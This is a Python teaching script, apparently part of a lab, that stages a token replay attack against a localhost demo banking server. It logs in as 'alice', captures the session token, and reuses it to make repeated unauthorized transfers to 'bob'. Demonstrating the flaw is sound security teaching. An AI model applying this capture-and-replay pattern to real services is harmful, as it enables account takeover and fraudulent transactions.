"""
ATTACKER SCRIPT - For Educational Purposes Only
Demonstrates a replay attack by capturing and replaying authentication tokens.
"""
import requests
import time
from typing import Optional, Dict


class ReplayAttacker:
    """Demonstrates replay attack vulnerability"""
    
    def __init__(self, base_url: str = "http://localhost:5000"):
        self.base_url = base_url
        self.captured_data: Dict = {}
    
    def capture_traffic(self, username: str, password: str) -> bool:
        """
        STEP 1: Capture legitimate traffic
        In a real attack, this would be done through network sniffing (e.g., Wireshark)
        or man-in-the-middle attack. For this demo, we simulate the capture.
        """
        print("\n" + "="*60)
        print("ATTACKER: Capturing network traffic...")
        print("="*60)
        
        try:
            # Simulate capturing a login request
            print(f"📡 Intercepting login request from {username}...")
            response = requests.post(
                f"{self.base_url}/login",
                json={"username": username, "password": password},
                timeout=5
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get("success"):
                    self.captured_data["token"] = data.get("token")
                    self.captured_data["username"] = username
                    
                    print(f"🎯 CAPTURED TOKEN: {self.captured_data['token']}")
                    print(f"   Username: {username}")
                    return True
            
            print("❌ Failed to capture valid authentication")
            return False
        except requests.exceptions.RequestException as e:
            print(f"❌ Connection error: {e}")
            return False
    
    def replay_attack(self, target_user: str, amount: float) -> bool:
        """
        STEP 2: Replay the captured token
        The attacker uses the captured token to perform unauthorized actions
        """
        if not self.captured_data.get("token"):
            print("❌ No captured token available")
            return False
        
        print("\n" + "="*60)
        print("ATTACKER: Launching replay attack...")
        print("="*60)
        
        token = self.captured_data["token"]
        print(f"🔓 Using captured token: {token}")
        print(f"💸 Attempting to transfer ${amount} to {target_user}...")
        
        try:
            # Replay the captured token to make unauthorized transfer
            response = requests.post(
                f"{self.base_url}/transfer",
                json={"to": target_user, "amount": amount},
                headers={"Authorization": token},
                timeout=5
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get("success"):
                    print(f"🚨 REPLAY ATTACK SUCCESSFUL!")
                    print(f"   Unauthorized transfer of ${amount} completed!")
                    print(f"   Victim's new balance: ${data.get('new_balance')}")
                    return True
            
            print(f"❌ Attack failed: {response.json().get('message', 'Unknown error')}")
            return False
        except requests.exceptions.RequestException as e:
            print(f"❌ Connection error: {e}")
            return False
    
    def multiple_replay_attacks(self, target_user: str, amount: float, count: int = 3):
        """
        STEP 3: Demonstrate multiple replays
        Shows that the same token can be used repeatedly (vulnerability!)
        """
        if not self.captured_data.get("token"):
            print("❌ No captured token available")
            return
        
        print("\n" + "="*60)
        print(f"ATTACKER: Launching {count} replay attacks...")
        print("="*60)
        
        successful_attacks = 0
        
        for i in range(count):
            print(f"\n[Attack {i+1}/{count}]")
            time.sleep(0.5)
            
            if self.replay_attack(target_user, amount):
                successful_attacks += 1
            else:
                break
        
        print("\n" + "="*60)
        print(f"Attack Summary: {successful_attacks}/{count} successful")
        print("="*60)


def demo_replay_attack(port: int = 5000):
    """Full demonstration of a replay attack"""
    print("\n" + "🚨 "*20)
    print("REPLAY ATTACK DEMONSTRATION")
    print("(For Educational Purposes Only)")
    print("🚨 "*20)
    
    attacker = ReplayAttacker(f"http://localhost:{port}")
    
    # Wait for user to acknowledge
    print("\nThis demo shows how replay attacks work:")
    print("1. Attacker captures legitimate authentication")
    print("2. Attacker replays the captured token")
    print("3. Unauthorized actions are performed")
    
    input("\nPress Enter to start the attack simulation...")
    
    # PHASE 1: Capture legitimate traffic
    print("\n" + "-"*60)
    print("PHASE 1: Traffic Capture")
    print("-"*60)
    if not attacker.capture_traffic("alice", "password123"):
        print("\n❌ Failed to capture authentication. Is the server running?")
        return
    
    time.sleep(2)
    
    # PHASE 2: Single replay attack
    print("\n" + "-"*60)
    print("PHASE 2: Single Replay Attack")
    print("-"*60)
    attacker.replay_attack("bob", 50)
    
    time.sleep(2)
    
    # PHASE 3: Multiple replay attacks
    print("\n" + "-"*60)
    print("PHASE 3: Multiple Replay Attacks")
    print("-"*60)
    print("The attacker can keep using the same token!")
    attacker.multiple_replay_attacks("bob", 50, count=3)
    
    print("\n" + "="*60)
    print("CONCLUSION: The server is vulnerable to replay attacks!")
    print("The same authentication token was used multiple times")
    print("to perform unauthorized transactions.")
    print("="*60 + "\n")


if __name__ == '__main__':
    demo_replay_attack(port=5000)
